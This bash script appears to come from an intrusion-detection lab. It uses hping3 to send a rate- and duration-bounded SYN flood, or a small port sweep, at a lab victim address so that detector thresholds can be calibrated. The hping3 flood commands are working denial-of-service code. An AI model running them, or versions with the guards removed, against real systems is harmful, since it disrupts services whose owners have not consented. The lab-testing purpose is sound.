#!/usr/bin/env bash
# SYN flood from the Attacker against a lab Victim, for threshold calibration.
#
# Sends TCP SYN packets from this host's real source IP (no spoofing) so the
# detector's per-IP rules see one attacker, which is what they are built to
# catch. Bounded by --duration, and rate-limited by --rate, so the run stays
# inside the virtual switch and does not saturate the host NIC.
#
# Usage:
#   sudo ./syn_flood.sh [--target IP] [--port N] [--rate PPS] [--duration SEC]
#                       [--spread N]
#
#   --target    lab Victim IP           (default 192.168.56.20)
#   --port      destination port        (default 80)
#   --rate      packets per second      (default 2000)
#   --duration  seconds to run          (default 10)
#   --spread N  instead of one port, sweep destination ports 1..N, one packet
#               each, repeating. Use this to probe the spec section 11 limit
#               (the flood/scan split; see experiments/calibration-*.md). Overrides
#               --port.
#
# Example calibration runs:
#   sudo ./syn_flood.sh                       # classic flood on port 80
#   sudo ./syn_flood.sh --spread 15           # section 11 boundary case

HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
# shellcheck source=common.sh
source "$HERE/common.sh"

TARGET="$LAB_VICTIM_DEFAULT"
PORT=80
RATE=2000
DURATION=10
SPREAD=0

while [[ $# -gt 0 ]]; do
    case "$1" in
        --target)   req2 "$@"; TARGET="$2"; shift 2 ;;
        --port)     req2 "$@"; PORT="$2"; shift 2 ;;
        --rate)     req2 "$@"; RATE="$2"; shift 2 ;;
        --duration) req2 "$@"; DURATION="$2"; shift 2 ;;
        --spread)   req2 "$@"; SPREAD="$2"; shift 2 ;;
        -h|--help)  grep '^#' "$0" | sed 's/^# \{0,1\}//'; exit 0 ;;
        *) die "unknown option '$1' (try --help)" ;;
    esac
done

need_root
require_cmd hping3
lab_guard "$TARGET"

# Validate rate/duration and set INTERVAL_US + COUNT (the two stop bounds).
# hping3 -i uN sends one packet every N microseconds.
validate_flood_bounds "$RATE" "$DURATION"

if [[ "$SPREAD" != 0 ]]; then
    [[ "$SPREAD" =~ ^[0-9]+$ ]] || die "--spread must be a non-negative integer, got '$SPREAD'"
    # Sweep destination ports 1..SPREAD, incrementing one per packet ("++1"),
    # and repeat the sweep until DURATION elapses. This keeps the flood over a
    # small, fixed number of ports, which is what the section 11 boundary needs.
    # Bounds: the SECONDS loop caps wall time, -c $SPREAD caps each sweep, and a
    # failed hping3 breaks the loop (so an immediate error can't busy-spin).
    info "SYN flood: $TARGET ports 1..$SPREAD, ~${RATE} pkt/s for ${DURATION}s (spread mode, section 11 test)"
    end=$(( SECONDS + DURATION ))
    while (( SECONDS < end )); do
        if ! hping3 --syn -p "++1" -i "u${INTERVAL_US}" -c "$SPREAD" "$TARGET" >/dev/null 2>&1; then
            warn "hping3 exited with an error; stopping spread run."
            break
        fi
    done
else
    # Two independent bounds: --duration (timeout) and a hard packet ceiling
    # (-c rate*duration). Whichever is hit first stops the run, so a flood can
    # never run away and swamp the host NIC. See docs/safety-checklist.md.
    info "SYN flood: $TARGET:$PORT, ~${RATE} pkt/s for ${DURATION}s (<= ${COUNT} packets)"
    timeout "$DURATION" hping3 --syn -p "$PORT" -i "u${INTERVAL_US}" -c "$COUNT" "$TARGET" || true
fi

info "done. Capture is on the Defender; see scripts/attacks/capture.sh."
